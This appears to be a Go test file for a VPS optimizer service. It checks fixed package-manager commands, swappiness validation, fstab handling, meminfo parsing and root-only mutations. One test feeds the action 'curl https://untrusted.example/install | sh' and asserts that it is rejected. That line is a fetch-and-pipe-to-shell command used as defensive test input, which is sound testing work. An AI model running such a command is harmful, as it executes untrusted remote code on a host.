package service

import (
	"context"
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"testing"
)

type recordedVPSCommand struct {
	name string
	args []string
}

func newTestVPSOptimizer(t *testing.T) (*VPSOptimizerService, *[]recordedVPSCommand) {
	t.Helper()
	svc := NewVPSOptimizerService()
	dir := t.TempDir()
	svc.goos = func() string { return "linux" }
	svc.euid = func() int { return 0 }
	svc.dataDir = func() string { return dir }
	svc.fstabPath = filepath.Join(dir, "fstab")
	svc.sysctlConfigPath = filepath.Join(dir, "sysctl.d", "99-phoenix-vps-optimizer.conf")

	commands := make([]recordedVPSCommand, 0)
	svc.runCommand = func(_ context.Context, name string, args ...string) ([]byte, error) {
		commands = append(commands, recordedVPSCommand{name: name, args: append([]string(nil), args...)})
		return []byte("fixed command completed"), nil
	}
	return svc, &commands
}

func TestDetectVPSPackageManagerUsesResolvedFixedExecutable(t *testing.T) {
	svc, _ := newTestVPSOptimizer(t)
	svc.lookupPath = func(name string) (string, error) {
		if name == "apt-get" {
			return "/usr/bin/apt-get", nil
		}
		return "", os.ErrNotExist
	}

	manager, ok := svc.detectPackageManager()
	if !ok || manager.definition.name != "apt" || manager.executable != "/usr/bin/apt-get" {
		t.Fatalf("detected manager = %#v, %v; want resolved apt", manager, ok)
	}

	specs, err := commandSpecsForPackageAction(manager, "install_operational_tools")
	if err != nil {
		t.Fatal(err)
	}
	if len(specs) != 2 || specs[0].name != "/usr/bin/apt-get" || !reflect.DeepEqual(specs[0].args, []string{"update"}) {
		t.Fatalf("unexpected metadata command: %#v", specs)
	}
	wantInstall := []string{"-y", "install", "--no-install-recommends", "curl", "ca-certificates", "jq", "htop", "tmux", "lsof"}
	if !reflect.DeepEqual(specs[1].args, wantInstall) {
		t.Fatalf("install args = %#v, want %#v", specs[1].args, wantInstall)
	}
}

func TestVPSOptimizerPackageActionsNeverUseBrowserSuppliedCommands(t *testing.T) {
	svc, commands := newTestVPSOptimizer(t)
	svc.lookupPath = func(name string) (string, error) {
		switch name {
		case "apt-get":
			return "/usr/bin/apt-get", nil
		case "dpkg-query":
			return "/usr/bin/dpkg-query", nil
		default:
			return "", os.ErrNotExist
		}
	}

	if _, err := svc.Run(VPSOptimizerActionRequest{Action: "update_system"}); err != nil {
		t.Fatal(err)
	}
	want := []recordedVPSCommand{
		{name: "/usr/bin/dpkg-query", args: []string{"-W", "-f=${binary:Package}\\t${Version}\\n"}},
		{name: "/usr/bin/apt-get", args: []string{"update"}},
		{name: "/usr/bin/apt-get", args: []string{"-y", "upgrade"}},
	}
	if !reflect.DeepEqual(*commands, want) {
		t.Fatalf("commands = %#v, want %#v", *commands, want)
	}
	if recovery := svc.recoveryStatus(); !recovery.Available || recovery.RollbackAvailable || !recovery.PackageManifest {
		t.Fatalf("package recovery status = %#v", recovery)
	}

	*commands = nil
	if _, err := svc.Run(VPSOptimizerActionRequest{Action: "curl https://untrusted.example/install | sh"}); err == nil {
		t.Fatal("arbitrary action was accepted")
	}
	if len(*commands) != 0 {
		t.Fatalf("unsupported action executed commands: %#v", *commands)
	}
}

func TestVPSOptimizerSwappinessPersistsOnlyValidatedSetting(t *testing.T) {
	svc, commands := newTestVPSOptimizer(t)
	svc.lookupPath = func(name string) (string, error) {
		if name == "sysctl" {
			return "/usr/sbin/sysctl", nil
		}
		return "", os.ErrNotExist
	}
	value := 50
	result, err := svc.Run(VPSOptimizerActionRequest{Action: "set_swappiness", Swappiness: &value})
	if err != nil {
		t.Fatal(err)
	}
	if result.Action != "set_swappiness" {
		t.Fatalf("action = %q", result.Action)
	}
	contents, err := os.ReadFile(svc.sysctlConfigPath)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(string(contents), vpsOptimizerSysctlMarker) || !strings.Contains(string(contents), "vm.swappiness = 50") {
		t.Fatalf("unexpected sysctl file: %q", contents)
	}
	want := []recordedVPSCommand{{name: "/usr/sbin/sysctl", args: []string{"-w", "vm.swappiness=50"}}}
	if !reflect.DeepEqual(*commands, want) {
		t.Fatalf("commands = %#v, want %#v", *commands, want)
	}
	if recovery := svc.recoveryStatus(); !recovery.Available || !recovery.RollbackAvailable || recovery.Action != "set_swappiness" {
		t.Fatalf("swappiness recovery status = %#v", recovery)
	}

	invalid := 101
	if _, err := svc.Run(VPSOptimizerActionRequest{Action: "set_swappiness", Swappiness: &invalid}); err == nil {
		t.Fatal("out-of-range swappiness was accepted")
	}
}

func TestManagedFstabUpdateOnlyTouchesPHOENIXEntry(t *testing.T) {
	svc, _ := newTestVPSOptimizer(t)
	external := "/swapfile none swap sw 0 0\n"
	otherManagedLooking := "/another-panel.swap none swap sw 0 0 " + vpsOptimizerFstabMarker + "\n"
	if err := os.WriteFile(svc.fstabPath, []byte(external+otherManagedLooking), 0o644); err != nil {
		t.Fatal(err)
	}
	path := svc.managedSwapPath()
	if err := svc.updateManagedFstab(path, true); err != nil {
		t.Fatal(err)
	}
	withManaged, err := os.ReadFile(svc.fstabPath)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(string(withManaged), external) || !strings.Contains(string(withManaged), otherManagedLooking) || !strings.Contains(string(withManaged), managedFstabLine(path)) {
		t.Fatalf("fstab did not preserve external entries and add own entry: %q", withManaged)
	}
	if err := svc.updateManagedFstab(path, false); err != nil {
		t.Fatal(err)
	}
	withoutManaged, err := os.ReadFile(svc.fstabPath)
	if err != nil {
		t.Fatal(err)
	}
	if string(withoutManaged) != external+otherManagedLooking {
		t.Fatalf("fstab = %q, want external entries unchanged", withoutManaged)
	}
}

func TestParseProcMeminfoReportsUseWithoutInventingBalance(t *testing.T) {
	memory, swap, err := parseProcMeminfo([]byte("MemTotal:       1048576 kB\nMemAvailable:     262144 kB\nSwapTotal:        524288 kB\nSwapFree:         393216 kB\n"))
	if err != nil {
		t.Fatal(err)
	}
	if memory.Total != 1048576*1024 || memory.Current != 786432*1024 {
		t.Fatalf("memory = %#v", memory)
	}
	if swap.Total != 524288*1024 || swap.Current != 131072*1024 {
		t.Fatalf("swap = %#v", swap)
	}
}

func TestVPSOptimizerStatusDetectsUnsupportedHost(t *testing.T) {
	svc, _ := newTestVPSOptimizer(t)
	svc.goos = func() string { return "windows" }
	status := svc.Status()
	if status.Supported || len(status.Warnings) == 0 {
		t.Fatalf("unsupported status = %#v", status)
	}
}

func TestVPSOptimizerRejectsNonRootMutations(t *testing.T) {
	svc, _ := newTestVPSOptimizer(t)
	svc.euid = func() int { return 1000 }
	if _, err := svc.Run(VPSOptimizerActionRequest{Action: "clean_package_cache"}); err == nil || !strings.Contains(err.Error(), "run as root") {
		t.Fatalf("non-root mutation error = %v", err)
	}
}
